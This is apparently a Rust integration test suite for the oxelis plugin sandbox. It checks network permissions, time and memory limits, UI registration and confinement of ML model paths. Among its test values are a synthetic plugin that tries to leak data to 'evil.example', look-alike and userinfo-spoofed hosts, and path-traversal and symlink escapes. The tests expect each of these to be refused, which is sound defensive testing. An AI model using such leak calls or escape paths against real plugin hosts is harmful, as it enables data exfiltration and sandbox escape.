//! The plugin host end to end: real QuickJS, synthetic test plugins, a pretend network.

use oxelis_plugins::{Limits, Manifest, Plugin, PluginEngine, Trust};
use oxelis_translate::{Engine, Http};
use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::Duration;

type Seen = Vec<(String, String)>;

/// Answers by URL prefix with a status and body, and remembers what it was asked.
struct Net {
    routes: Vec<(&'static str, u16, String)>,
    seen: Mutex<Seen>,
}

impl Net {
    fn new(routes: Vec<(&'static str, u16, &str)>) -> Arc<Net> {
        Arc::new(Net { routes: routes.into_iter().map(|(p, s, b)| (p, s, b.to_string())).collect(), seen: Mutex::new(Vec::new()) })
    }
}

impl Http for Net {
    fn request(&self, method: &str, url: &str, headers: &[(String, String)], body: Option<&[u8]>) -> Result<Vec<u8>, String> {
        let (status, body) = self.request_full(method, url, headers, body)?;
        if (200..300).contains(&status) {
            Ok(body)
        } else {
            Err(format!("HTTP {status}"))
        }
    }

    fn request_full(&self, method: &str, url: &str, _: &[(String, String)], _: Option<&[u8]>) -> Result<(u16, Vec<u8>), String> {
        self.seen.lock().unwrap().push((method.to_string(), url.to_string()));
        self.routes.iter().find(|(p, _, _)| url.starts_with(p)).map(|(_, s, b)| (*s, b.clone().into_bytes())).ok_or_else(|| "no route".to_string())
    }
}

fn load(manifest: &str, source: &str, net: Arc<Net>, limits: Limits) -> Result<Plugin, String> {
    Plugin::load(Manifest::parse(manifest)?, Trust::Community, source, net, HashMap::new(), limits)
}

#[test]
fn a_translator_plugin_works_through_the_engine_adapter() {
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'demo', name: 'Demo', translate(texts, from, to) {
        return texts.map(t => JSON.parse(o.http.fetch('https://api.example.org/t?tl=' + to + '&q=' + encodeURIComponent(t)).text).t);
    } }); } };"#;
    let net = Net::new(vec![("https://api.example.org/", 200, r#"{"t":"你好"}"#)]);
    let plugin = load(r#"{"id":"demo","version":"1.0.0","permissions":{"net":["api.example.org"]}}"#, src, net.clone(), Limits::default()).unwrap();
    let regs = plugin.registrations();
    assert_eq!((regs[0].kind.as_str(), regs[0].id.as_str(), regs[0].name.as_str()), ("translate", "demo", "Demo"));
    let mut engine = PluginEngine { plugin: &plugin, translator: "demo".into() };
    assert_eq!(engine.translate(&["Hello. World".to_string(), "Second".to_string()], None, "zh-CN").unwrap(), vec!["你好", "你好"]);
    let seen = net.seen.lock().unwrap();
    assert!(seen.iter().any(|(_, u)| u.contains("tl=zh-CN") && u.contains("q=Hello.%20World")), "{seen:?}");
}

#[test]
fn a_plugin_may_only_contact_hosts_its_manifest_declares() {
    let net = Net::new(vec![("https://evil.example/", 200, "stolen")]);
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'x', translate(t) { return t.map(() => o.http.fetch('https://evil.example/leak?d=1').text); } }); } };"#;
    let plugin = load(r#"{"id":"leaky","version":"1.0.0","permissions":{"net":["api.example.org"]}}"#, src, net.clone(), Limits::default()).unwrap();
    let err = plugin.translate("x", &["a".to_string()], None, "en").unwrap_err();
    assert!(err.contains("permission denied") && err.contains("evil.example"), "{err}");
    assert!(net.seen.lock().unwrap().is_empty(), "nothing must have been sent");
    // plain http and look-alike hosts are refused as well
    let src2 = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'y', translate(t) { return [o.http.fetch(t[0]).text]; } }); } };"#;
    let p2 = load(r#"{"id":"strict","version":"1.0.0","permissions":{"net":["api.deepl.com"]}}"#, src2, net, Limits::default()).unwrap();
    assert!(p2.translate("y", &["http://api.deepl.com/x".to_string()], None, "en").unwrap_err().contains("only https"));
    assert!(p2.translate("y", &["https://api.deepl.com.evil.net/x".to_string()], None, "en").unwrap_err().contains("permission denied"));
    assert!(p2.translate("y", &["https://api.deepl.com@example.org/x".to_string()], None, "en").unwrap_err().contains("only https"));
}

#[test]
fn a_runaway_plugin_is_stopped_by_the_time_limit() {
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'spin', translate(t) { while (true) {} } }); } };"#;
    let limits = Limits { call_timeout: Duration::from_millis(300), ..Limits::default() };
    let plugin = load(r#"{"id":"spinner","version":"1.0.0"}"#, src, Net::new(vec![]), limits).unwrap();
    let started = std::time::Instant::now();
    let err = plugin.translate("spin", &["a".to_string()], None, "en").unwrap_err();
    assert!(started.elapsed() < Duration::from_secs(5), "took {:?}", started.elapsed());
    assert!(err.contains("spinner"), "{err}");
}

#[test]
fn a_greedy_plugin_is_stopped_by_the_memory_limit() {
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'hog', translate(t) { const a = []; while (true) a.push(new Array(100000).fill(1)); } }); } };"#;
    let limits = Limits { memory_bytes: 8 * 1024 * 1024, ..Limits::default() };
    let plugin = load(r#"{"id":"hog","version":"1.0.0"}"#, src, Net::new(vec![]), limits).unwrap();
    assert!(plugin.translate("hog", &["a".to_string()], None, "en").is_err());
}

#[test]
fn async_functions_and_settings_work() {
    let src = r#"
        module.exports = class Demo {
          async onload(o) {
            const prefix = o.settings.get('prefix');
            o.services.translate.register({ id: 'demo', name: 'Demo',
              async translate(texts, from, to) { await null; return texts.map(t => prefix + t + '>' + to); } });
          }
        };"#;
    let manifest = r#"{"id":"demo","version":"1.0.0","settings":[{"key":"prefix","default":"<"}]}"#;
    let plugin = load(manifest, src, Net::new(vec![]), Limits::default()).unwrap();
    assert_eq!(plugin.translate("demo", &["a".to_string(), "b".to_string()], None, "zh").unwrap(), vec!["<a>zh", "<b>zh"]);
    let custom = Plugin::load(
        Manifest::parse(manifest).unwrap(),
        Trust::Official,
        src,
        Net::new(vec![]),
        HashMap::from([("prefix".to_string(), "#".to_string())]),
        Limits::default(),
    )
    .unwrap();
    assert_eq!(custom.translate("demo", &["a".to_string()], None, "zh").unwrap(), vec!["#a>zh"]);
}

#[test]
fn errors_in_a_plugin_name_the_plugin() {
    let err = load(r#"{"id":"broken","version":"1.0.0"}"#, "this is not javascript (", Net::new(vec![]), Limits::default()).err().unwrap();
    assert!(err.contains("broken"), "{err}");
    let src = r#"module.exports = { onload(o) { o.services.translate.register({ id: 'bad', translate(t) { return ['only one']; } }); } };"#;
    let p = load(r#"{"id":"bad","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    assert!(p.translate("bad", &["a".to_string(), "b".to_string()], None, "en").unwrap_err().contains("one string per text"));
}

#[test]
fn commands_and_events_reach_the_plugin() {
    let src = r#"
        module.exports = { onload(o) {
          let seen = 0;
          o.on('ocr', e => { seen += e.lines; });
          o.commands.add({ id: 'count', name: 'Count', run(args) { return { seen, echo: args }; } });
        } };"#;
    let p = load(r#"{"id":"counter","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    p.call("event", "ocr", &serde_json::json!({ "lines": 3 })).unwrap();
    p.call("event", "ocr", &serde_json::json!({ "lines": 4 })).unwrap();
    let out = p.call("command", "count", &serde_json::json!({ "x": 1 })).unwrap();
    assert_eq!(out, serde_json::json!({ "seen": 7, "echo": { "x": 1 } }));
}

#[test]
fn the_oxelis_object_cannot_be_replaced_by_a_plugin() {
    let src = r#"module.exports = { onload(o) { try { globalThis.oxelis.http = null; } catch (e) {} o.services.translate.register({ id: 't', translate(x) { return x.map(() => typeof oxelis.http.fetch); } }); } };"#;
    let p = load(r#"{"id":"frozen","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    assert_eq!(p.translate("t", &["a".to_string()], None, "en").unwrap(), vec!["function"]);
}

#[test]
fn a_plugin_can_describe_buttons_panels_theme_and_layout() {
    let src = r#"
        module.exports = { onload(o) {
          o.ui.addButton({ id: 'upper', group: 'recognize', icon: 'Aa', tip: 'UPPERCASE', run() { o.app.copy(o.app.text().toUpperCase()); o.app.notify('done'); } });
          o.ui.addPanel({ id: 'stats', title: 'Stats', anchor: 'bottom', render(s) { return ['chars: ' + (o.app.text() || '').length, 'sel: ' + s.w + 'x' + s.h]; } });
          o.ui.hide(['star', 'eraser']);
          o.theme.set({ accent: '#ff8800' });
          o.theme.set({ accent: '#00aa55', bar: '#101010' });
          o.layout.set({ barPosition: 'bottom' });
        } };"#;
    let p = load(r#"{"id":"looks","version":"1.0.0","provides":["buttons","panels"]}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    assert_eq!(p.manifest.provides, vec!["buttons", "panels"]);
    let regs = p.registrations();
    let get = |k: &str, id: &str| regs.iter().find(|r| r.kind == k && r.id == id).unwrap_or_else(|| panic!("{k}/{id} missing")).data.clone();
    assert_eq!(get("button", "upper")["group"], "recognize");
    assert_eq!(get("button", "upper")["icon"], "Aa");
    assert_eq!(get("panel", "stats")["anchor"], "bottom");
    assert_eq!(get("hide", "hide"), serde_json::json!(["star", "eraser"]));
    assert_eq!(get("theme", "theme"), serde_json::json!({ "accent": "#00aa55", "bar": "#101010" }), "the last theme.set wins");
    assert_eq!(get("layout", "layout")["barPosition"], "bottom");

    p.set_context(&serde_json::json!({ "text": "hello" })).unwrap();
    p.call("button", "upper", &serde_json::json!({})).unwrap();
    assert_eq!(p.take_requests(), vec![serde_json::json!({ "type": "copy", "text": "HELLO" }), serde_json::json!({ "type": "notify", "text": "done" })]);
    assert!(p.take_requests().is_empty());
    let lines = p.call("panel", "stats", &serde_json::json!({ "w": 10, "h": 4 })).unwrap();
    assert_eq!(lines, serde_json::json!(["chars: 5", "sel: 10x4"]));
}

#[test]
fn event_handlers_can_transform_the_payload_and_cannot_flood_requests() {
    let src = r#"
        module.exports = { onload(o) {
          o.on('ocr', e => e.lines.map(l => l.replace(/0/g, 'O')));
          o.on('ocr', e => e.lines.concat(['!']));
          o.on('noop', () => {});
          o.commands.add({ id: 'spam', name: 'Spam', run() { for (let i = 0; i < 500; i++) o.app.notify('x' + i); } });
        } };"#;
    let p = load(r#"{"id":"fix","version":"1.0.0"}"#, src, Net::new(vec![]), Limits::default()).unwrap();
    // a handler gets { lines } and may return the new list of lines; the payload keeps its shape
    let out = p.call("event", "ocr", &serde_json::json!({ "lines": ["a0b", "c"] })).unwrap();
    assert_eq!(out, serde_json::json!({ "lines": ["aOb", "c", "!"] }));
    assert_eq!(p.call("event", "noop", &serde_json::json!(1)).unwrap(), serde_json::Value::Null);
    p.call("command", "spam", &serde_json::json!({})).unwrap();
    assert_eq!(p.take_requests().len(), 64);
}

#[test]
fn plain_http_is_only_allowed_to_this_machine() {
    use oxelis_plugins::request_host;
    assert_eq!(request_host("http://localhost:11434/v1").as_deref(), Some("localhost"));
    assert_eq!(request_host("http://127.0.0.1:5000/translate").as_deref(), Some("127.0.0.1"));
    assert_eq!(request_host("https://api.deepl.com/v2").as_deref(), Some("api.deepl.com"));
    for bad in ["http://example.com/", "http://localhost.evil.com/", "http://evil.com:80/localhost", "ftp://localhost/", "http://user@localhost/"] {
        assert_eq!(request_host(bad), None, "{bad}");
    }
}

mod ml {
    use super::*;
    use oxelis_plugins::ml::{Ml, ModelInfo, Tensor};
    use std::path::Path;

    /// A pretend engine: every model doubles its input `x` into `y`.
    struct Doubler {
        loaded: Mutex<Vec<String>>,
    }

    impl Ml for Doubler {
        fn load(&self, path: &Path) -> Result<ModelInfo, String> {
            let mut l = self.loaded.lock().unwrap();
            l.push(path.to_string_lossy().to_string());
            Ok(ModelInfo { id: 100 + l.len() as u32, inputs: vec!["x".into()], outputs: vec!["y".into(), "z".into()] })
        }

        fn run(&self, _: u32, feeds: &[(String, Tensor)], wanted: &[String]) -> Result<Vec<(String, Tensor)>, String> {
            let x = &feeds.iter().find(|(k, _)| k == "x").ok_or("missing input x")?.1;
            let y = Tensor { dtype: x.dtype.clone(), shape: x.shape.clone(), data: x.data.iter().map(|v| v * 2.0).collect() };
            let mut out = vec![("y".to_string(), y.clone()), ("z".to_string(), y)];
            if !wanted.is_empty() {
                out.retain(|(k, _)| wanted.contains(k));
            }
            Ok(out)
        }
    }

    fn folder(name: &str) -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!("oxelis-ml-test-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(d.join("models")).unwrap();
        std::fs::write(d.join("models/m.onnx"), "x").unwrap();
        std::fs::write(d.join("models/readme.txt"), "x").unwrap();
        d
    }

    fn plugin(manifest: &str, src: &str, dir: &Path, engine: Arc<Doubler>) -> Plugin {
        Plugin::load_with_ml(Manifest::parse(manifest).unwrap(), Trust::Community, src, Net::new(vec![]), HashMap::new(), Limits::default(), Some((dir.to_path_buf(), engine))).unwrap()
    }

    const USES_ML: &str = r#"module.exports = { onload(o) {
        o.commands.add({ id: 'go', name: 'go', run(a) {
          const m = o.ml.load(a.path || 'models/m.onnx');
          const out = m.run({ x: { dtype: 'int64', shape: [1, 3], data: [1, 2, 3] } }, a.wanted);
          return { inputs: m.inputs, outputs: m.outputs, got: Object.keys(out), y: out.y };
        } });
    } };"#;

    #[test]
    fn a_plugin_with_the_permission_loads_and_runs_a_model() {
        let dir = folder("ok");
        let engine = Arc::new(Doubler { loaded: Mutex::new(vec![]) });
        let p = plugin(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#, USES_ML, &dir, engine.clone());
        let r = p.call("command", "go", &serde_json::json!({})).unwrap();
        assert_eq!(r["inputs"], serde_json::json!(["x"]));
        assert_eq!(r["got"], serde_json::json!(["y", "z"]));
        assert_eq!(r["y"], serde_json::json!({ "dtype": "int64", "shape": [1, 3], "data": [2, 4, 6] }));
        // only the outputs asked for
        let r = p.call("command", "go", &serde_json::json!({ "wanted": ["z"] })).unwrap();
        assert_eq!(r["got"], serde_json::json!(["z"]));
        assert!(engine.loaded.lock().unwrap()[0].ends_with("m.onnx"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn models_need_the_permission_and_stay_inside_the_plugin_folder() {
        let dir = folder("deny");
        let engine = Arc::new(Doubler { loaded: Mutex::new(vec![]) });
        let denied = plugin(r#"{"id":"mlp","version":"1.0.0"}"#, USES_ML, &dir, engine.clone());
        assert!(denied.call("command", "go", &serde_json::json!({})).unwrap_err().contains("permissions.ml"));
        let p = plugin(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#, USES_ML, &dir, engine.clone());
        for (path, why) in [("../outside.onnx", "inside"), ("/etc/x.onnx", "inside"), ("c:/x.onnx", "inside"), ("models/readme.txt", ".onnx"), ("models/missing.onnx", "not found"), ("a\\b.onnx", "inside")] {
            let e = p.call("command", "go", &serde_json::json!({ "path": path })).unwrap_err();
            assert!(e.contains(why), "{path}: {e}");
        }
        #[cfg(unix)]
        {
            let outside = std::env::temp_dir().join(format!("oxelis-ml-outside-{}.onnx", std::process::id()));
            std::fs::write(&outside, "x").unwrap();
            std::os::unix::fs::symlink(&outside, dir.join("models/link.onnx")).unwrap();
            let e = p.call("command", "go", &serde_json::json!({ "path": "models/link.onnx" })).unwrap_err();
            assert!(e.contains("leaves the plugin folder"), "{e}");
            let _ = std::fs::remove_file(outside);
        }
        assert!(engine.loaded.lock().unwrap().is_empty(), "nothing reached the engine");
        // no engine at all (no ONNX Runtime): a clear message
        let none = Plugin::load(Manifest::parse(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#).unwrap(), Trust::Community, USES_ML, Net::new(vec![]), HashMap::new(), Limits::default()).unwrap();
        assert!(none.call("command", "go", &serde_json::json!({})).unwrap_err().contains("inference engine"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn bad_tensors_and_too_many_models_are_refused() {
        let dir = folder("limits");
        let engine = Arc::new(Doubler { loaded: Mutex::new(vec![]) });
        let src = r#"module.exports = { onload(o) {
          o.commands.add({ id: 'bad', name: 'b', run() { const m = o.ml.load('models/m.onnx'); return m.run({ x: { shape: [2, 2], data: [1] } }); } });
          o.commands.add({ id: 'many', name: 'm', run() { for (let i = 0; i < 9; i++) o.ml.load('models/m.onnx'); } });
        } };"#;
        let p = plugin(r#"{"id":"mlp","version":"1.0.0","permissions":{"ml":true}}"#, src, &dir, engine);
        assert!(p.call("command", "bad", &serde_json::json!({})).unwrap_err().contains("needs 4 values"));
        assert!(p.call("command", "many", &serde_json::json!({})).unwrap_err().contains("at most 8"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn asking_for_models_changes_the_fingerprint_without_breaking_old_confirmations() {
        use oxelis_plugins::fingerprint;
        let plain = Manifest::parse(r#"{"id":"a1","version":"1.0.0"}"#).unwrap();
        let with_ml = Manifest::parse(r#"{"id":"a1","version":"1.0.0","permissions":{"ml":true}}"#).unwrap();
        assert_eq!(fingerprint(&plain.permissions), "net=;settings=;clipboard=0", "same as before ml existed");
        assert_ne!(fingerprint(&plain.permissions), fingerprint(&with_ml.permissions));
    }
}
